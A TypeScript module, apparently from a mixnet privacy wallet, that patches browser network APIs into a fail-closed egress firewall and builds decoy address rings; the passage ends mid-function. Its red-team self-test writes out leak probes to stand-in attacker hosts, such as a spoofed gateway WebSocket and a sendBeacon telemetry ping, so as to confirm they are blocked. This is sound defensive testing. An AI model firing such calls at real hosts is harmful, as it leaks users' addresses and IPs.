import { getAddress, isHexString, keccak256, solidityPacked } from 'ethers';

export const REGISTRY_ADDRESS = '0x7ae3a3615Fdc76b7089c0339ec0A9A3A78f53632';
export const DEPLOY_TX_HASH = '0x15ffa8bbc8b48da16d04479b7552ec7714830c0bba529261289d3ac8df1a7b87';
export const ATTESTATION_TX_HASH = '0x652b4659ab0a2c2bb7cb3c85f5411b0e47b5c1f025f3ed3de7fd43358bf54f34';
export const SPLIT_TRANSFER_TX_HASH = '0x7a567f6edf2fb3beda39f84790f1c8c5f67b2ff75f47a7881813060fcae29d2e';
export const SOURCIFY_URL = `https://repo.sourcify.dev/97/${REGISTRY_ADDRESS}`;
export const AUDITOR_ADDRESS = '0xC98302d93a5F851bC31aFC75877432774B9938fF';

export const VERIFIED_CLI_BASELINE = {
  generatedAt: '2026-12-26T10:08:33Z',
  runtime: 'Node.js v24.22.3 + @nymproject/mix-fetch@3.1.2 + mix-dns@0.3.7 + mix-websocket@0.3.7',
  clearnetIp: '117.5.x.x (redacted)',
  mixnetExitIp: '81.27.110.207',
  nymNodeId: 3067,
  nymLocation: 'DK',
  nymEd25519: '2EuLeKmywDnNqELtiovbFxVhPS9U1R3g6imVUnUZje9u',
  postBootClearnetSockets: 0,
  tunnelBootMs: 9425,
  readPoolA: 'https://bsc-testnet-rpc.publicnode.com',
  broadcastPoolB: 'https://data-seed-prebsc-2-s1.bnbchain.org:8545',
  flows: [
    { flowName: 'BSC Testnet Live Block & Challenge', chain: 'BSC Testnet (97)', rpcMethod: 'eth_blockNumber (2048B)', clearnetMs: 231, mixnetMs: 4999, result: '#150707949' },
    { flowName: 'k=8 Epoch-Pinned Anonymous Balance Batch', chain: 'BSC Testnet (97)', rpcMethod: 'eth_getBalance (8x ? 2048B)', clearnetMs: 260, mixnetMs: 1444, result: '0.0783 tBNB (2048B)' },
    { flowName: 'BSC Mainnet Head Verification', chain: 'BSC Mainnet (56)', rpcMethod: 'eth_blockNumber (2048B)', clearnetMs: 173, mixnetMs: 7378, result: '#141581629' },
    { flowName: 'opBNB Mainnet L2 Head Verification', chain: 'opBNB Mainnet (204)', rpcMethod: 'eth_blockNumber (2048B)', clearnetMs: 249, mixnetMs: 19002, result: '#220650868' },
    { flowName: 'DNS-over-Mixnet RPC Resolution (mixDNS)', chain: 'BSC Testnet (97)', rpcMethod: 'mixDNS (A record)', clearnetMs: 17, mixnetMs: 8909, result: '104.20.24.117 / 172.66.146.203' },
    { flowName: 'Live BSC newHeads Stream (MixWebSocket)', chain: 'BSC Testnet (97)', rpcMethod: 'eth_subscribe("newHeads")', clearnetMs: 218, mixnetMs: 2564, result: '3 blocks (#150708101..#150708103)' },
    { flowName: 'opBNB Testnet L2 Head Verification', chain: 'opBNB Testnet (5611)', rpcMethod: 'eth_blockNumber (2048B)', clearnetMs: 475, mixnetMs: 7032, result: '#237881312' },
    { flowName: 'k=8 EIP-1186 MPT Proof Ring + Cross-RPC Quorum', chain: 'BSC Testnet (97)', rpcMethod: 'eth_getProof (8x + quorum)', clearnetMs: 260, mixnetMs: 6941, result: 'VERIFIED depth=8 ? root 0x2ac266e9...' },
    { flowName: 'ERC-8004 Agent Registry (0x8004...BD9e) over Nym', chain: 'BSC Testnet (97)', rpcMethod: 'eth_getCode + name() + symbol()', clearnetMs: 231, mixnetMs: 10793, result: 'AgentIdentity (AGENT) ? 130B' },
  ],
};

// Pure EOA-only decoy pool (Red-Team v2.0: ZERO smart contracts / ERC-20 tokens so `eth_getCode` cannot strip decoys!)
export const CANONICAL_BSC_DECOY_POOL: readonly string[] = [
  '0x8894E0a0c962CB723c1976a4421c95949bE2D4E3',
  '0xF977814e90dA44bFA03b6295A0616a897441aceC',
  '0x28C6c06298d514Db089934071355E5743bf21d60',
  '0x21a31Ee1afC51d94C2eFcCAa2092aD1028285549',
  '0xDFd5293D8e347dFe59E90eFd55b2956a1343963d',
  '0x56Eddb7aa87536c09CCc2793473599fD21A8b17F',
  '0x9696f59E4d72E237BE84fFD425DCaD154Bf96976',
  '0x4976A4A02f38326660D17bf34b431dC6e2eb2327',
  '0xD551234Ae421e3BCBA99A0Da6d736074f22192FF',
  '0x3f5CE5FBFe3E9af3971dD833D26bA9b5C936f0bE',
  '0x0681d8Db095565FE8A346fA0277bFfdE9C0eDBBF',
  '0xFE9e8709d3215310075d67E3ed32A380CCf451C8',
  '0x4E9ce36E442e55EcD9025B9a6E0D88485d628A67',
  '0xBE0eB53F46cd790Cd13851d5EFf43D12404d33E8',
  '0x3cD751E6b0078Be393132286c442345e5DC49699',
  '0xb5d85CBf7cB3EE0D56b3bB207D5Fc4B82f43F511',
  '0xeb2629a2734e272Bcc07BDA959863f316F4bD4Cf',
  '0x71660c4005BA85c37ccec55d0C4493E66Fe775d3',
  '0x503828976D22510aad0201ac7EC88293211D23Da',
  '0xddFabCdc4D8FfC6d5beaf154f18B778f892A0740',
  '0xA090e606E30bD747d4E6245a1517EbE430F0057e',
  '0x267be1C1D684F78cb4F6a176C4911b741E4Ffdc0',
  '0x0A869d79a7052C7f1b55a8EbAbbEa3420F0D1E13',
  '0xE853c56864A2ebe4576a807D26Fdc4A0adA51919',
];

export type EgressVector = 'fetch' | 'xhr' | 'websocket' | 'sendBeacon' | 'eventSource' | 'webrtc' | 'webtransport' | 'worker';

export interface FirewallLogEntry {
  id: number;
  time: string;
  vector: EgressVector;
  target: string;
  action: 'BLOCKED' | 'ALLOWED_NYM_EXCEPTION' | 'ALLOWED_SAME_ORIGIN';
  reason: string;
}

export interface RedTeamProbeResult {
  vector: EgressVector;
  attackName: string;
  target: string;
  blocked: boolean;
  detail: string;
}

export class BrowserEgressFirewall {
  private active = false;
  private seq = 0;
  private allowedGateways = new Set<string>();
  private onLog?: (entry: FirewallLogEntry) => void;

  private origFetch?: typeof window.fetch;
  private origRequestUrlGet?: () => string;
  private origXhrOpen?: typeof XMLHttpRequest.prototype.open;
  private origWS?: typeof WebSocket;
  private origBeacon?: typeof navigator.sendBeacon;
  private origES?: typeof EventSource;
  private origRTC?: typeof RTCPeerConnection;
  private origWebkitRTC?: typeof RTCPeerConnection;
  private origWebTransport?: unknown;
  private origSharedWorker?: unknown;
  private origWorker?: unknown;
  private origCreateElement?: typeof Document.prototype.createElement;
  private origCreateElementNS?: typeof Document.prototype.createElementNS;
  private origIframeCWDesc?: PropertyDescriptor;
  private origIframeCDDesc?: PropertyDescriptor;

  constructor(onLog?: (entry: FirewallLogEntry) => void) {
    this.onLog = onLog;
  }

  public syncGateways(hosts: string[]) {
    for (const h of hosts) {
      if (h) this.allowedGateways.add(h.toLowerCase());
    }
  }

  public getGatewayCount(): number {
    return this.allowedGateways.size;
  }

  public isArmed(): boolean {
    return this.active;
  }

  private evaluate(vector: EgressVector, rawTarget: string): { allowed: boolean; action: FirewallLogEntry['action']; reason: string } {
    if (vector === 'webrtc') {
      return {
        allowed: false,
        action: 'BLOCKED',
        reason: 'WebRTC RTCPeerConnection blocked unconditionally (prevents STUN/ICE real-IP leak)',
      };
    }

    if (vector === 'webtransport') {
      return {
        allowed: false,
        action: 'BLOCKED',
        reason: 'WebTransport HTTP/3 QUIC egress blocked unconditionally',
      };
    }

    if (vector === 'worker') {
      if (rawTarget.startsWith('blob:')) {
        return { allowed: true, action: 'ALLOWED_SAME_ORIGIN', reason: 'Local in-memory blob: Worker URL (smolmix-wasm)' };
      }
      return { allowed: false, action: 'BLOCKED', reason: `Blocked external/data/SharedWorker clearnet escape (${rawTarget})` };
    }

    if (rawTarget.startsWith('blob:') || rawTarget.startsWith('data:')) {
      return { allowed: true, action: 'ALLOWED_SAME_ORIGIN', reason: 'Local in-memory blob/data URL (smolmix-wasm Worker)' };
    }

    let u: URL;
    try {
      u = new URL(rawTarget, window.location.origin);
    } catch {
      return { allowed: false, action: 'BLOCKED', reason: `Malformed URL blocked (${rawTarget})` };
    }

    if (u.origin.toLowerCase() === window.location.origin.toLowerCase()) {
      return { allowed: true, action: 'ALLOWED_SAME_ORIGIN', reason: 'Strict exact same-origin app route/asset' };
    }

    const host = u.hostname.toLowerCase().replace(/^\[|\]$/g, '');
    const proto = u.protocol.toLowerCase();
    const port = u.port;

    if ((vector === 'fetch' || vector === 'xhr') && proto === 'https:' && host === 'validator.nymtech.net' && (port === '' || port === '443') && u.pathname.startsWith('/api/v1/')) {
      return { allowed: true, action: 'ALLOWED_NYM_EXCEPTION', reason: 'Nym Exception #1: validator.nymtech.net/api/v1/* topology discovery' };
    }

    if (vector === 'websocket' && proto === 'wss:') {
      const validPort = port === '9000' || port === '9001';
      if (validPort && this.allowedGateways.has(host)) {
        return { allowed: true, action: 'ALLOWED_NYM_EXCEPTION', reason: `Nym Exception #2: topology-verified TLS Nym Entry Gateway (${host}:${port})` };
      }
      return { allowed: false, action: 'BLOCKED', reason: `Blocked unverified WebSocket host (${host}:${port || 'default'}) — not in live bonded Nym entry gateway directory` };
    }
    if (vector === 'websocket' && proto === 'ws:') {
      return { allowed: false, action: 'BLOCKED', reason: `Blocked plaintext ws:// WebSocket (${host}) — TLS wss:// mandatory` };
    }

    return { allowed: false, action: 'BLOCKED', reason: `Fail-closed firewall blocked clearnet ${vector} egress to ${host}` };
  }

  private emit(vector: EgressVector, target: string, action: FirewallLogEntry['action'], reason: string) {
    this.onLog?.({
      id: ++this.seq,
      time: new Date().toISOString().slice(11, 23),
      vector,
      target,
      action,
      reason,
    });
  }

  public arm() {
    if (this.active || typeof window === 'undefined') return;
    const self = this;
    const win = window as unknown as Record<string, unknown>;

    this.origFetch = window.fetch.bind(window);
    this.origRequestUrlGet =
      typeof Request !== 'undefined'
        ? (Object.getOwnPropertyDescriptor(Request.prototype, 'url')?.get as (() => string) | undefined)
        : undefined;
    window.fetch = (input: RequestInfo | URL, init?: RequestInit) => {
      // Round-3 HIGH-2 + Round-4 HIGH-2 FIX: Distinguish true Request instances AND read native
      // Request.prototype.url getter (defeats Object.defineProperty(req, 'url', ...) shadowing!)
      const isReq = typeof Request !== 'undefined' && input instanceof Request;
      const url = isReq
        ? self.origRequestUrlGet
          ? self.origRequestUrlGet.call(input)
          : input.url
        : String(input);
      const v = self.evaluate('fetch', url);
      self.emit('fetch', url, v.action, v.reason);
      if (!v.allowed) return Promise.reject(new Error(`[GhostWire Firewall] ${v.reason}`));
      return self.origFetch!(isReq ? input : url, { ...init, redirect: 'error' });
    };

    this.origXhrOpen = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (this: XMLHttpRequest, method: string, url: string | URL, async?: boolean, user?: string | null, pass?: string | null) {
      const target = typeof url === 'string' ? url : url.toString();
      const v = self.evaluate('xhr', target);
      self.emit('xhr', target, v.action, v.reason);
      if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
      return self.origXhrOpen!.call(this, method, target, async ?? true, user ?? null, pass ?? null);
    } as typeof XMLHttpRequest.prototype.open;

    this.origWS = window.WebSocket;
    const OrigWS = this.origWS;
    const GuardedWS = function (url: string | URL, protocols?: string | string[]) {
      const target = typeof url === 'string' ? url : url.toString();
      const v = self.evaluate('websocket', target);
      self.emit('websocket', target, v.action, v.reason);
      if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
      return protocols !== undefined ? new OrigWS(target, protocols) : new OrigWS(target);
    } as unknown as typeof WebSocket;
    GuardedWS.prototype = OrigWS.prototype;
    Object.assign(GuardedWS, { CONNECTING: OrigWS.CONNECTING, OPEN: OrigWS.OPEN, CLOSING: OrigWS.CLOSING, CLOSED: OrigWS.CLOSED });
    win.WebSocket = GuardedWS;

    if (typeof Navigator !== 'undefined' && typeof Navigator.prototype?.sendBeacon === 'function') {
      // Round-3 HIGH-3 FIX: Patch Navigator.prototype.sendBeacon directly (defeats prototype.call bypass!)
      this.origBeacon = Navigator.prototype.sendBeacon;
      Navigator.prototype.sendBeacon = function (this: Navigator, url: string | URL, data?: BodyInit | null) {
        const target = typeof url === 'string' ? url : String(url);
        const v = self.evaluate('sendBeacon', target);
        self.emit('sendBeacon', target, v.action, v.reason);
        if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
        return self.origBeacon!.call(this, target, data);
      };
    } else if (typeof navigator.sendBeacon === 'function') {
      this.origBeacon = navigator.sendBeacon.bind(navigator);
      navigator.sendBeacon = (url: string | URL, data?: BodyInit | null) => {
        const target = typeof url === 'string' ? url : String(url);
        const v = self.evaluate('sendBeacon', target);
        self.emit('sendBeacon', target, v.action, v.reason);
        if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
        return self.origBeacon!(target, data);
      };
    }

    if (typeof window.EventSource !== 'undefined') {
      this.origES = window.EventSource;
      const OrigES = this.origES;
      const GuardedES = function (url: string | URL, init?: EventSourceInit) {
        const target = typeof url === 'string' ? url : url.toString();
        const v = self.evaluate('eventSource', target);
        self.emit('eventSource', target, v.action, v.reason);
        if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
        return new OrigES(target, init);
      } as unknown as typeof EventSource;
      GuardedES.prototype = OrigES.prototype;
      win.EventSource = GuardedES;
    }

    if (typeof window.RTCPeerConnection !== 'undefined') {
      this.origRTC = window.RTCPeerConnection;
      const GuardedRTC = function (cfg?: RTCConfiguration) {
        const target = JSON.stringify(cfg?.iceServers ?? [{ urls: 'stun:default' }]);
        const v = self.evaluate('webrtc', target);
        self.emit('webrtc', target, v.action, v.reason);
        throw new Error(`[GhostWire Firewall] ${v.reason}`);
      } as unknown as typeof RTCPeerConnection;
      win.RTCPeerConnection = GuardedRTC;
      if (typeof win.webkitRTCPeerConnection !== 'undefined') {
        this.origWebkitRTC = win.webkitRTCPeerConnection as typeof RTCPeerConnection;
        win.webkitRTCPeerConnection = GuardedRTC;
      }
    }

    if (typeof win.WebTransport !== 'undefined') {
      this.origWebTransport = win.WebTransport;
      win.WebTransport = function (url: string | URL) {
        const target = typeof url === 'string' ? url : url.toString();
        const v = self.evaluate('webtransport', target);
        self.emit('webtransport', target, v.action, v.reason);
        throw new Error(`[GhostWire Firewall] ${v.reason}`);
      };
    }

    if (typeof win.SharedWorker !== 'undefined') {
      // Round-3 HIGH-1 FIX: Block SharedWorker unconditionally!
      this.origSharedWorker = win.SharedWorker;
      win.SharedWorker = function (url: string | URL) {
        const target = typeof url === 'string' ? url : String(url);
        self.emit('worker', target, 'BLOCKED', `SharedWorker unconditionally blocked (${target})`);
        throw new Error(`[GhostWire Firewall] SharedWorker unconditionally blocked (${target})`);
      };
    }

    // Round-3 HIGH-1 + Round-4 HIGH-3 FIX: Block `document.createElement('iframe')` AND lock down
    // HTMLIFrameElement.prototype.contentWindow/contentDocument so `window.frames[window.length - 1]`
    // can NEVER expose an unpatched `about:blank` WindowProxy with clearnet WebRTC/WebSocket!
    if (typeof Document !== 'undefined' && typeof Document.prototype?.createElement === 'function') {
      this.origCreateElement = Document.prototype.createElement;
      Document.prototype.createElement = function (this: Document, tagName: string, options?: ElementCreationOptions) {
        if (String(tagName).toLowerCase() === 'iframe') {
          self.emit('webrtc', 'document.createElement(iframe)', 'BLOCKED', 'Blocked iframe creation to prevent window.frames unpatched realm escape');
          throw new Error('[GhostWire Firewall] Blocked iframe creation (prevents unpatched window.frames WebRTC/WS escape)');
        }
        return self.origCreateElement!.call(this, tagName, options);
      } as typeof Document.prototype.createElement;
    }
    if (typeof Document !== 'undefined' && typeof Document.prototype?.createElementNS === 'function') {
      this.origCreateElementNS = Document.prototype.createElementNS;
      Document.prototype.createElementNS = function (this: Document, ns: string | null, qualifiedName: string, options?: ElementCreationOptions) {
        if (String(qualifiedName).toLowerCase().endsWith('iframe')) {
          self.emit('webrtc', 'document.createElementNS(iframe)', 'BLOCKED', 'Blocked namespaced iframe creation');
          throw new Error('[GhostWire Firewall] Blocked namespaced iframe creation');
        }
        return self.origCreateElementNS!.call(this, ns, qualifiedName, options);
      } as typeof Document.prototype.createElementNS;
    }
    if (typeof HTMLIFrameElement !== 'undefined' && HTMLIFrameElement.prototype) {
      this.origIframeCWDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentWindow');
      this.origIframeCDDesc = Object.getOwnPropertyDescriptor(HTMLIFrameElement.prototype, 'contentDocument');
      try {
        Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', {
          configurable: true,
          get() {
            self.emit('webrtc', 'about:blank#iframe.contentWindow', 'BLOCKED', 'Blocked iframe fresh-realm escape (prevents unpatched WebRTC/WS)');
            return null;
          },
        });
        Object.defineProperty(HTMLIFrameElement.prototype, 'contentDocument', {
          configurable: true,
          get() {
            self.emit('webrtc', 'about:blank#iframe.contentDocument', 'BLOCKED', 'Blocked iframe fresh-realm document escape');
            return null;
          },
        });
      } catch {}
    }

    if (typeof win.Worker !== 'undefined') {
      this.origWorker = win.Worker;
      const OrigW = this.origWorker as new (url: string, opts?: unknown) => unknown;
      const GuardedW = function (url: string | URL, opts?: unknown) {
        const target = typeof url === 'string' ? url : url.toString();
        const v = self.evaluate('worker', target);
        self.emit('worker', target, v.action, v.reason);
        if (!v.allowed) throw new Error(`[GhostWire Firewall] ${v.reason}`);
        return new OrigW(target, opts);
      };
      GuardedW.prototype = OrigW.prototype;
      win.Worker = GuardedW;
    }

    this.active = true;
  }

  public disarm() {
    if (!this.active || typeof window === 'undefined') return;
    const win = window as unknown as Record<string, unknown>;
    if (this.origFetch) window.fetch = this.origFetch;
    if (this.origXhrOpen) XMLHttpRequest.prototype.open = this.origXhrOpen;
    if (this.origWS) win.WebSocket = this.origWS;
    if (this.origBeacon) {
      if (typeof Navigator !== 'undefined' && Navigator.prototype) {
        Navigator.prototype.sendBeacon = this.origBeacon;
      } else {
        navigator.sendBeacon = this.origBeacon;
      }
    }
    if (this.origES) win.EventSource = this.origES;
    if (this.origRTC) win.RTCPeerConnection = this.origRTC;
    if (this.origWebkitRTC) win.webkitRTCPeerConnection = this.origWebkitRTC;
    if (this.origWebTransport) win.WebTransport = this.origWebTransport;
    if (this.origSharedWorker) win.SharedWorker = this.origSharedWorker;
    if (this.origWorker) win.Worker = this.origWorker;
    if (this.origCreateElement && typeof Document !== 'undefined' && Document.prototype) {
      Document.prototype.createElement = this.origCreateElement;
    }
    if (this.origCreateElementNS && typeof Document !== 'undefined' && Document.prototype) {
      Document.prototype.createElementNS = this.origCreateElementNS;
    }
    if (typeof HTMLIFrameElement !== 'undefined' && HTMLIFrameElement.prototype) {
      try {
        if (this.origIframeCWDesc) Object.defineProperty(HTMLIFrameElement.prototype, 'contentWindow', this.origIframeCWDesc);
        if (this.origIframeCDDesc) Object.defineProperty(HTMLIFrameElement.prototype, 'contentDocument', this.origIframeCDDesc);
      } catch {}
    }
    this.active = false;
  }

  public async runSevenVectorRedTeam(): Promise<RedTeamProbeResult[]> {
    const out: RedTeamProbeResult[] = [];

    // 1. Direct clearnet BSC RPC fetch
    try {
      await window.fetch('https://bsc-testnet-rpc.publicnode.com', { method: 'POST', body: '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}' });
      out.push({ vector: 'fetch', attackName: 'Direct Clearnet BSC RPC fetch()', target: 'https://bsc-testnet-rpc.publicnode.com', blocked: false, detail: 'LEAKED — clearnet fetch succeeded!' });
    } catch (e) {
      out.push({ vector: 'fetch', attackName: 'Direct Clearnet BSC RPC fetch()', target: 'https://bsc-testnet-rpc.publicnode.com', blocked: true, detail: (e as Error).message });
    }

    // 2. XHR IP probe
    try {
      const xhr = new XMLHttpRequest();
      xhr.open('GET', 'https://api4.ipify.org?format=json', true);
      xhr.abort();
      out.push({ vector: 'xhr', attackName: 'XMLHttpRequest Clearnet IP Exfil', target: 'https://api4.ipify.org?format=json', blocked: false, detail: 'LEAKED — XHR.open allowed!' });
    } catch (e) {
      out.push({ vector: 'xhr', attackName: 'XMLHttpRequest Clearnet IP Exfil', target: 'https://api4.ipify.org?format=json', blocked: true, detail: (e as Error).message });
    }

    // 3. Clearnet WebSocket RPC
    try {
      const ws = new WebSocket('wss://bsc-testnet-rpc.publicnode.com');
      ws.close();
      out.push({ vector: 'websocket', attackName: 'Clearnet BSC WebSocket Bypass', target: 'wss://bsc-testnet-rpc.publicnode.com', blocked: false, detail: 'LEAKED — WebSocket opened!' });
    } catch (e) {
      out.push({ vector: 'websocket', attackName: 'Clearnet BSC WebSocket Bypass', target: 'wss://bsc-testnet-rpc.publicnode.com', blocked: true, detail: (e as Error).message });
    }

    // 4. Audit Fix #1: Trojan Nym Gateway Subdomain Spoof on port 9001!
    try {
      const ws = new WebSocket('wss://evil-nym-gateway.attacker.invalid:9001/');
      ws.close();
      out.push({ vector: 'websocket', attackName: 'Trojan Nym-Gateway Subdomain Spoof (:9001)', target: 'wss://evil-nym-gateway.attacker.invalid:9001/', blocked: false, detail: 'LEAKED — Trojan gateway spoof succeeded!' });
    } catch (e) {
      out.push({ vector: 'websocket', attackName: 'Trojan Nym-Gateway Subdomain Spoof (:9001)', target: 'wss://evil-nym-gateway.attacker.invalid:9001/', blocked: true, detail: (e as Error).message });
    }

    // 5. sendBeacon background telemetry
    try {
      navigator.sendBeacon('https://tracker.clearnet-leak.invalid/ping', 'addr=0x...');
      out.push({ vector: 'sendBeacon', attackName: 'navigator.sendBeacon Telemetry Ping', target: 'https://tracker.clearnet-leak.invalid/ping', blocked: false, detail: 'LEAKED — sendBeacon fired!' });
    } catch (e) {
      out.push({ vector: 'sendBeacon', attackName: 'navigator.sendBeacon Telemetry Ping', target: 'https://tracker.clearnet-leak.invalid/ping', blocked: true, detail: (e as Error).message });
    }

    // 6. EventSource SSE stream
    try {
      const es = new EventSource('https://stream.clearnet-rpc.invalid/events');
      es.close();
      out.push({ vector: 'eventSource', attackName: 'EventSource SSE Metadata Stream', target: 'https://stream.clearnet-rpc.invalid/events', blocked: false, detail: 'LEAKED — EventSource opened!' });
    } catch (e) {
      out.push({ vector: 'eventSource', attackName: 'EventSource SSE Metadata Stream', target: 'https://stream.clearnet-rpc.invalid/events', blocked: true, detail: (e as Error).message });
    }

    // 7. WebRTC STUN real-IP leak
    try {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }] });
      pc.close();
      out.push({ vector: 'webrtc', attackName: 'WebRTC STUN/ICE Clearnet IP Leak', target: 'stun:stun.l.google.com:19302', blocked: false, detail: 'LEAKED — RTCPeerConnection created!' });
    } catch (e) {
      out.push({ vector: 'webrtc', attackName: 'WebRTC STUN/ICE Clearnet IP Leak', target: 'stun:stun.l.google.com:19302', blocked: true, detail: (e as Error).message });
    }

    // 8. Red-Team v2.0: Plaintext ws:// TLS downgrade attempt on Nym gateway port 9001
    try {
      const ws = new WebSocket('ws://185.100.86.112:9001/');
      ws.close();
      out.push({ vector: 'websocket', attackName: 'Plaintext ws:// TLS Downgrade (:9001)', target: 'ws://185.100.86.112:9001/', blocked: false, detail: 'LEAKED — plaintext ws:// opened!' });
    } catch (e) {
      out.push({ vector: 'websocket', attackName: 'Plaintext ws:// TLS Downgrade (:9001)', target: 'ws://185.100.86.112:9001/', blocked: true, detail: (e as Error).message });
    }

    // 9. Red-Team v3.0: WebTransport HTTP/3 QUIC clearnet bypass (uses live constructor when present + emits telemetry!)
    {
      const target = 'https://quic-tracker.clearnet.invalid/';
      const WT = (window as unknown as Record<string, unknown>).WebTransport as (new (u: string) => { close?: () => void }) | undefined;
      if (typeof WT === 'function') {
        try {
          const wt = new WT(target);
          wt.close?.();
          out.push({ vector: 'webtransport', attackName: 'WebTransport HTTP/3 QUIC Bypass', target, blocked: false, detail: 'LEAKED — WebTransport created!' });
        } catch (e) {
          out.push({ vector: 'webtransport', attackName: 'WebTransport HTTP/3 QUIC Bypass', target, blocked: true, detail: (e as Error).message });
        }
      } else {
        const v = this.evaluate('webtransport', target);
        this.emit('webtransport', target, v.action, v.reason);
        out.push({ vector: 'webtransport', attackName: 'WebTransport HTTP/3 QUIC Bypass', target, blocked: !v.allowed, detail: v.reason });
      }
    }

    return out;
  }
}

export function generateSaltHex(): string {
  const b = new Uint8Array(32);
  crypto.getRandomValues(b);
  return '0x' + Array.from(b, (x) => x.toString(16).padStart(2, '0')).join('');
}

/**
 * Audit v1.2 Fix #1: Persists the local 32-byte vault salt per epoch in browser localStorage
 * so repeated wallet refreshes / clicks emit the EXACT SAME k-element decoy set (defeating
 * cross-session Intersection Attacks). Never leaves the browser.
 */
export function getOrCreatePersistentEpochSalt(epochId: string): string {
  const key = `ghostwire_epoch_salt_${epochId}`;
  if (typeof window !== 'undefined') {
    try {
      const existing = window.localStorage.getItem(key);
      if (existing && isHexString(existing, 32)) {
        return existing;
      }
      const fresh = generateSaltHex();
      window.localStorage.setItem(key, fresh);
      return fresh;
    } catch {
      return generateSaltHex();
    }
  }
  return generateSaltHex();
}

/**
 * Round-3 CRIT-1 FIX: Persists the epoch-anchored historical EOA decoy pool per `epochId` in browser
 * localStorage so repeated clicks & reloads ALWAYS draw from the exact same EOA universe —
 * preserving 100% Epoch-Pinned Intersection Resistance while defeating BOTH static-pool and
 * 1-query latest-block subtraction!
 */
export function getPersistentEpochEoaPool(epochId: string): string[] | null {
  if (typeof window === 'undefined') return null;
  try {
    const raw = window.localStorage.getItem(`ghostwire_epoch_eoa_pool_${epochId}`);
    if (!raw) return null;
    const arr = JSON.parse(raw) as unknown;
    if (Array.isArray(arr) && arr.length >= 16 && arr.every((a) => typeof a === 'string' && /^0x[0-9a-fA-F]{40}$/.test(a))) {
      return arr;
    }
  } catch {}
  return null;
}

export function savePersistentEpochEoaPool(epochId: string, addrs: string[]): void {
  if (typeof window === 'undefined' || addrs.length < 16) return;
  try {
    window.localStorage.setItem(`ghostwire_epoch_eoa_pool_${epochId}`, JSON.stringify(addrs));
  } catch {}
}

export function redactIpPrefix(ip: string): string {
  const cleaned = String(ip || '').trim().replace(/^::ffff:/i, '');
  const parts = cleaned.split('.');
  return parts.length === 4 ? `${parts[0]}.${parts[1]}.x.x (redacted)` : 'redacted';
}

/**
 * Red-Team v2.0: Constant-Envelope 2048B UTF-8 byte-length JSON-RPC payload padding.
 * Makes single `eth_blockNumber` calls, `eth_sendRawTransaction`, and `k=8` decoy batches
 * identical UTF-8 byte length (2048B) against HTTP payload-size traffic analysis.
 */
export function padJsonRpcConstant(obj: object, envelopeSize = 2048): string {
  const raw = JSON.stringify(obj);
  const rawBytes = new TextEncoder().encode(raw).byteLength;
  if (rawBytes <= envelopeSize) {
    return raw + ' '.repeat(envelopeSize - rawBytes);
  }
  const rem = rawBytes % envelopeSize;
  return rem === 0 ? raw : raw + ' '.repeat(envelopeSize - rem);
}

export function samplePoissonDelayBrowser(meanMs = 350, maxMs = 1200): number {
  const buf = new Uint32Array(1);
  crypto.getRandomValues(buf);
  const u = Math.max(1e-6, (buf[0] + 1) / 4294967297);
  return Math.min(maxMs, Math.max(120, Math.round(-Math.log(u) * meanMs)));
}

export function buildEpochPinnedRingBrowser(
  targetAddress: string,
  saltHex: string,
  epochId: string,
  k: number,
  candidatePool?: readonly string[]
) {
  if (!isHexString(saltHex, 32)) throw new Error('Salt must be 32 bytes');
  const target = getAddress(targetAddress.toLowerCase());
  const sourcePool = candidatePool && candidatePool.length >= k ? candidatePool : CANONICAL_BSC_DECOY_POOL;
  const pool = Array.from(new Set(sourcePool.map((a) => getAddress(a.toLowerCase())))).filter(
    (a) => a.toLowerCase() !== target.toLowerCase()
  );
  const clampedK = Math.max(2, Math.min(16, k, pool.length + 1));

  const scored = pool.map((cand) => ({
    addr: cand,
    score: keccak256(solidityPacked(['bytes32', 'string', 'address', 'address'], [saltHex, epochId, target, cand])),
  }));
  scored.sort((a, b) => (a.score < b.score ? -1 : a.score > b.score ? 1 : 0));

  const ring = [target, ...scored.slice(0, clampedK - 1).map((x) => x.addr)];
  const sortedCanonical = [...ring].sort((a, b) => a.toLowerCase().localeCompare(b.toLowerCase()));
  const ringFingerprint = keccak256(solidityPacked(['string', 'address[]'], [epochId, sortedCanonical]));
  const shuffled = [...ring];
  for (let i = shuffled.length - 1; i > 0; i--) {
    const range = i + 1;
    const limit = Math.floor(0x100000000 / range) * range;
    const buf = new Uint32Array(1);
    let r = 0;
    do {
      crypto.getRandomValues(buf);
      r = buf[0];
    } while (r >= limit);
    const j = r % range;
    [shuffled[i], shuffled[j]] = [shuffled[j], shuffled[i]];
  }

  return {
    k: clampedK,
    epochId,
    ringFingerprint,
    targetIndex: shuffled.findIndex((a) => a.toLowerCase() === target.toLowerCase()),
    shuffledAddresses: shuffled,
    entropyBits: Number(Math.log2(clampedK).toFixed(3)),
  };
}

export function getIsoWeekEpoch(now = new Date()): string {
  const d = new Date(Date.UTC(now.getUTCFullYear(), now.getUTCMonth(), now.getUTCDate()));
  const dayNum = d.getUTCDay() || 7;
  d.setUTCDate(d.getUTCDate() + 4 - dayNum);
  const yearStart = new Date(Date.UTC(d.getUTCFullYear(), 0, 1));
  const week = Math.ceil(((d.getTime() - yearStart.getTime()) / 86400000 + 1) / 7);
  return `${d.getUTCFullYear()}-W${String(week).padStart(2, '0')}`;
}

export function simulateIntersectionBrowser(targetAddress: string, k: number, refreshes: number) {
  const target = getAddress(targetAddress.toLowerCase());
  const salt = generateSaltHex();
  const epochId = getIsoWeekEpoch();
  const pool = CANONICAL_BSC_DECOY_POOL.map((a) => getAddress(a.toLowerCase())).filter(
    (a) => a.toLowerCase() !== target.toLowerCase()
  );

  let naiveSet: Set<string> | null = null;
  let pinnedSet: Set<string> | null = null;
  let sampleRing: ReturnType<typeof buildEpochPinnedRingBrowser> | null = null;

  for (let r = 0; r < refreshes; r++) {
    const copy = [...pool];
    const rnd = new Uint32Array(copy.length);
    crypto.getRandomValues(rnd);
    for (let i = copy.length - 1; i > 0; i--) {
      const j = rnd[i] % (i + 1);
